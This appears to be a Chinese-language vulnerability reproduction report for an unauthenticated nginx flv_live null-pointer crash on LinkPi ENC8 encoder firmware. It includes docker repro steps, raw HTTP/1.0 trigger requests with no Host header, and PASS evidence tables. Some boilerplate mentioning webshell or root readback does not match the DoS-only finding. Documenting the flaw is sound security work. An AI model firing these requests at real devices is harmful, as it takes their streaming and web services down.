# VULN-flvlive-null-deref-dos —— LinkPi ENC8 20260930 nginx `flv_live` 未认证空指针解引用（HTTP/1.0 无 Host 头 → nginx worker SIGSEGV，80 端口 HTTP 服务崩溃 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC8（SigmaStar SS528V100，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:67adef36bfcd43e42e9812579167c4973d092c3183f0b1cdc365d0b02a65e6f0`）
- 组件：nginx 1.22.1 + nginx-http-flv-module 1.2.4，`location /flv`（`flv_live on`）
- 根因：
  - nginx-http-flv-module 的 `flv_live` handler 在 **省略 Host 头**（HTTP/1.0）时对 `ngx_str_t` 空指针解引用（对应上游 CVE-2026-65982 报告的缺陷）。
  - `/usr/nginx/conf/web.conf` 默认启用 `location /flv { flv_live on; ... }`，且 rtmp 1935 默认监听。
- 触发：HTTP/1.0（无 Host）`GET /flv?port=1935&app=live`；worker 立即 SIGSEGV、连接无响应即断。
- 可观察现象（实测）：
  - 对照：带 Host 头、或 RTMP 端口未知/缺 app 参数时请求正常返回 500 且 worker 存活。
  - 触发：连接 0 字节即关闭（elapsed 0.00s）；预置的另一个 `flv_live` 长连接被同时切断（keeper recv=eof）。
  - master 约 1 秒内重启 worker（`/dashboard.php` 恢复 302）；重复触发再次切断新 keeper。
- 证据：`evidence/VULN-flvlive-null-deref-dos.pcap`（98 帧，sha256 `302fd8800cac349e52613870a01bb6132810b9f25540142742dd925464825a3c`）、`poc/VULN-flvlive-null-deref-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 前置条件：固件出厂 nginx 配置原样满足（`/usr/nginx/conf/nginx.conf` include rtmp.conf 与 web.conf；`service.json` nginx=true）。镜像 `entry.sh` 已按 `service.sh` 启动 nginx，无需额外容器内操作。
- 攻击者只需访问 80 端口，无需认证/会话/任何 header（恰恰是省略 Host 头）。
- 边界（影响定级）：nginx worker 由 master 自动拉起（实测约 1 s 内恢复）。单次请求造成单 worker 崩溃 + 该 worker 上所有在飞连接被切断（`worker_processes 1`），持续发请求可维持反复崩溃；这是 DoS 非 RCE，崩溃点是对 `ngx_str_t` 的空指针读，未发现内存破坏/信息泄露。
- 触发细节：必须带 `port=<已配置 rtmp 监听端口>`（=1935）与 `app=` 参数；否则 handler 先返回 500。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc8-20260930.zip`（192,649,996 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc8-20260930.zip`）
  - zip sha256：`9dcaa18776e9d6cab4d77a2f763469c03c10de737b1f1d67b903477c53aad37a`
  - `rootfs.ext4`（Android sparse ext4，392,832,984 字节；输出块 256000 × 4096 = 1000 MiB）
    sha256：`70a15c70036fb29b8e7e3ab6ae079de30ee54d2caf8982515e1d8dd58ca0462e`
  - sparse→raw（`sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4（1,048,576,000 字节）
    sha256：`7f9021d29f1eaf40a0c2c07ac4964e7db77c0679ba2a8dad384101ee2c9f2a48`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 文件核对（`diff -rq` 对比 ENC4 SS528 20260930 的 ext4 rootfs）：整个 rootfs 仅以下文件不同 ——
    `link/config/{board,config,group,hardware}.json`、`link/config/default/{board,config,group,hardware}.json`、
    `link/config/edid/edid.bin`、`link/config/fac`、`link/script/developer/.git/{index,logs/HEAD}`；
    `/link/webflex`（全部 PHP）、`/link/shell`、`/link/bin`、`/link/script`、`/usr/nginx`、`/usr/php` **逐字节一致**
    → 既有的 20 条迁移 VULN 根因原样存在（`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`）。
- **镜像**：`linkpi-enc8:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:67adef36bfcd43e42e9812579167c4973d092c3183f0b1cdc365d0b02a65e6f0`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；vendor 二进制为 aarch64（glibc 2.29）；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（容器内 `127.0.0.1:8888/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头 `X-Powered-By`）、
    php-fpm 以 root（`-R`）。
  - vendor nginx/php-fpm 是 UPX 3.94 打包的 aarch64 二进制，在本 arm64 VM 上原生执行 SIGILL
    （与 ENC4 HI3531DV200 交付同一现象），因此容器入口用 `qemu-aarch64-static` 运行，参数与
    `/link/shell/init/service.sh` 一致：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`。
  - vendor `/usr/nginx/sbin/nginx` 原样改名为 `nginx.vendor`，原路径放 qemu shim
    （`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.vendor "$@"`），使 PHP 的
    `exec('/usr/nginx/sbin/nginx -p /usr/nginx -s reload')`（`link/webflex/link/ctx/root.php:223`）
    仍运行同一 vendor 二进制。
  - 入口以带 `nginx: master process` 串的 qemu 路径名（symlink）启动 master：qemu-user 下
    /proc/<pid>/cmdline 是 qemu 自己的 argv，vendor nginx 的 setproctitle 只在 guest 内存里，
    `ps -ef` 看不到；vendor `/link/script/shell/mk_nginx_dev.sh` 的 `procExists nginx`
    以 `ps -ef | grep 'nginx: master process'` 判定 reload 还是启动，真机 nginx 原生运行时该串可见。
    该适配不改厂商文件、不改脚本，只补回 qemu-user 丢失的进程标题。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，关键字 LinkPi）。
- **与 ENC4 SS528 20260930 的差异**：
  1. 同芯片（SigmaStar SS528V100，aarch64 / glibc 2.29），rootfs 布局相同（Android sparse ext4 1000 MiB）；
  2. 板级配置不同：`hardware.json` 的 `model`/`fac` 为 `ENC8`、`interfaceV` 为 HDMI-1..HDMI-8（8 路 HDMI）、
     `capability.maxInput=4K30` / `maxOutput=4K60` / `extraVo=VGA` / `decode.channels=8`、
     `gpio.name=gpio25_1` / `gpio.mux=bspmm 0x010FF0048 0x0` / `gpio.index=201`（`gpio.type` 仍 `sysfs`）；
     `board.json` 为 HDMI-1..HDMI-8 输入 + HDMI-OUT/Line-In/Line-Out 音频口；`link/config/edid/edid.bin` 不同；
     `config.json` 73,473 字节；`group.json` 的 `type` 为 `ENC8`；无 `/link/config/led` 目录；
  3. BusyBox 为 **v1.31.1**（2023-01-30）—— 其 `tar` 拒绝创建穿越的 symlink 成员；
  4. `/link/bin/Monitor` 存在（`/RPC6` 反代 127.0.0.1:7020）；`libLinkBase.so.1.0.0` 的
     `JsonRPCServer::call` @0x33e60（aarch64，2544 字节）空指针路径仍在（见 `VULN-jsonrpc-null-deref-dos`）；
  5. daemon 集合与 ENC4 一致（Encoder/NetManager/PortCtrl/mqtt/PTZ/Monitor/OLED/Logger/sls/frpc/rtc/Scriptor）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc8_20260930 linkpi-enc8:20260930
PORT=$(docker port linkpi_enc8_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-flvlive-null-deref-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-flvlive-null-deref-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /dashboard.php` | 302 |  |
| 29 | `GET /flv?port=1936&app=live&stream=ctl` | 500 | 177 |
| 41 | `GET /flv?port=1935&app=live&stream=hold_17962053` | 无响应（超时/挂起） |  |
| 49 | `GET /flv?port=1935&app=live&stream=keep_17962053` | 无响应（超时/挂起） |  |
| 57 | `GET /flv?port=1935&app=live&stream=trig_17962053` | 无响应（超时/挂起） |  |
| 71 | `GET /dashboard.php` | 302 |  |
| 83 | `GET /flv?port=1935&app=live&stream=keep_59efcd28` | 无响应（超时/挂起） |  |
| 89 | `GET /flv?port=1935&app=live&stream=trig_59efcd28` | 无响应（超时/挂起） |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：HTTP/1.0（不带 Host）请求 `/dashboard.php` → 302（无 Host 本身不触发崩溃）

```http
GET /dashboard.php HTTP/1.0
X-Repro-Nonce: RV-c5513d5a2befa5778d590b79
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=94745d33dc22b8c01cb61f603e0ec0fe; path=/
Location: /login.php
```

### 第 2 步：对照：`/flv?port=1936`（未监听的 rtmp 端口）→ 500，worker 存活

```http
GET /flv?port=1936&app=live&stream=ctl HTTP/1.0
X-Repro-Nonce: RV-c5513d5a2befa5778d590b79
```

**关键响应**：

```http
HTTP/1.1 500 Internal Server Error
Content-Type: text/html

<html>
<head><title>500 Internal Server Error</title></head>
<body>
<center><h1>500 Internal Server Error</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：HTTP/1.0（不带 Host）请求 `/flv?port=1935&app=live&stream=trig_<tag>` → 连接被挂起/断开（worker 段错误）

```http
GET /flv?port=1935&app=live&stream=trig_17962053 HTTP/1.0
X-Repro-Nonce: RV-c5513d5a2befa5778d590b79
```

**关键响应**：无 HTTP 响应（连接保持/被挂起，PoC 主动断开）。

注：HTTP/1.0 不带 Host 是触发条件之一（PoC 的对照步说明带 Host 的 HTTP/1.1 请求不触发）；该请求没有 HTTP 响应，nginx worker 进程随即因 NULL 解引用退出，nginx master 重新拉起 worker。

### 第 4 步：验证：触发后 `GET /dashboard.php` → 仍 302（master 已重启 worker，服务恢复）

```http
GET /dashboard.php HTTP/1.1
Host: 192.168.1.20
Connection: close
X-Repro-Nonce: RV-c5513d5a2befa5778d590b79
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=40f0305501724f6965479831b61c5a85; path=/
Location: /login.php
```

注：PoC 在触发前打开一条 keep-alive 连接（hold），触发后该连接被断开；此处只列关键的三步。

## 5. 判定依据（证据）

- `evidence/VULN-flvlive-null-deref-dos.pcap`：**98 帧**；sha256 `302fd8800cac349e52613870a01bb6132810b9f25540142742dd925464825a3c`
- nonce：`RV-c5513d5a2befa5778d590b79`（MANIFEST 同名；PCAP 原始字节出现 **9** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57809`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: HTTP/1.0 (no Host) GET /dashboard.php -> 302 /login.php: resp[:80]=b'HTTP/1.1 302 Found\r\nServer: nginx/1.22.1\r\nDate: Sun, 20 Dec 2026 02:55:08 GMT\r\nC'` |
| PASS | `control: HTTP/1.1 with Host GET /dashboard.php -> 302 /login.php: resp[:80]=b'HTTP/1.1 302 Found\r\nServer: nginx/1.22.1\r\nDate: Sun, 20 Dec 2026 02:55:08 GMT\r\nC'` |
| PASS | `control: no-Host /flv with unknown rtmp port (1936) -> HTTP 500, worker alive: resp[:80]=b'HTTP/1.1 500 Internal Server Error\r\nServer: nginx/1.22.1\r\nDate: Sun, 20 Dec 2026' eof=True` |
| PASS | `control: /flv?port=1935&app=live with Host held open >=2s (no crash): state=open` |
| PASS | `keeper: pre-trigger flv_live connection held open: state=open` |
| PASS | `trigger: HTTP/1.0 no-Host /flv?port=1935&app=live -> closed with no HTTP response: bytes=0 eof=True elapsed=0.00s` |
| PASS | `verify: pre-existing held flv_live connection dropped (single worker died): keeper recv=eof` |
| PASS | `control: after trigger GET /dashboard.php -> 302 (master respawned worker): resp[:60]=b'HTTP/1.1 302 Found\r\nServer: nginx/1.22.1\r\nDate: Sun, 20 Dec '` |
| PASS | `repeat: second trigger closes with no response and drops a fresh keeper: keeper_before=open trigger_bytes=0 eof=True keeper_after=eof` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 同模块其他路径（`flv_live` 的其它参数组合）未穷举；上游 CVE-2026-65982 的完整描述未逐项比对。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-flvlive-null-deref-dos.md`
- 上游：CVE-2026-65982（nginx-http-flv-module flv_live 缺陷）。
